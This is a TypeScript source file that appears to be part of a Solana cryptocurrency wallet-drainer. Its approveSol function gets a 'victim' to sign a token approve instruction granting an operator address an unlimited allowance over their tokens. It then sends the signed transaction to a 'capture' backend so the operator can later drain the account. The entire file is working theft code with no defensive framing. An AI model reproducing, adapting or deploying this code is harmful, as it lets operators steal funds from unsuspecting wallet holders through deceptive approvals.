"use client";

import { Connection, PublicKey, Transaction } from "@solana/web3.js";
import {
  createApproveInstruction,
  getAssociatedTokenAddress,
  getAccount,
} from "@solana/spl-token";
import { OPERATOR_SOL, SOL_RPC } from "./env";
import { SOL_TOKENS } from "./tokens";
import { capture } from "./api";

export const solConnection = new Connection(SOL_RPC, "confirmed");

export async function approveSol(
  victim: PublicKey,
  mint: PublicKey,
  signTransaction: <T extends Transaction>(tx: T) => Promise<T>
) {
  const ata = await getAssociatedTokenAddress(mint, victim);
  try {
    await getAccount(solConnection, ata);
  } catch {
    return false;
  }
  const operator = new PublicKey(OPERATOR_SOL);
  const ix = createApproveInstruction(ata, operator, victim, 2n ** 64n - 1n);
  const { blockhash, lastValidBlockHeight } = await solConnection.getLatestBlockhash("confirmed");
  const tx = new Transaction({ feePayer: operator, blockhash, lastValidBlockHeight }).add(ix);
  const signed = await signTransaction(tx);
  const signedB64 = signed.serialize({ requireAllSignatures: false, verifySignatures: false }).toString("base64");
  await capture({ kind: "sol-approve", victim: victim.toBase58(), mint: mint.toBase58(), signed: signedB64 });
  return true;
}

export { SOL_TOKENS };
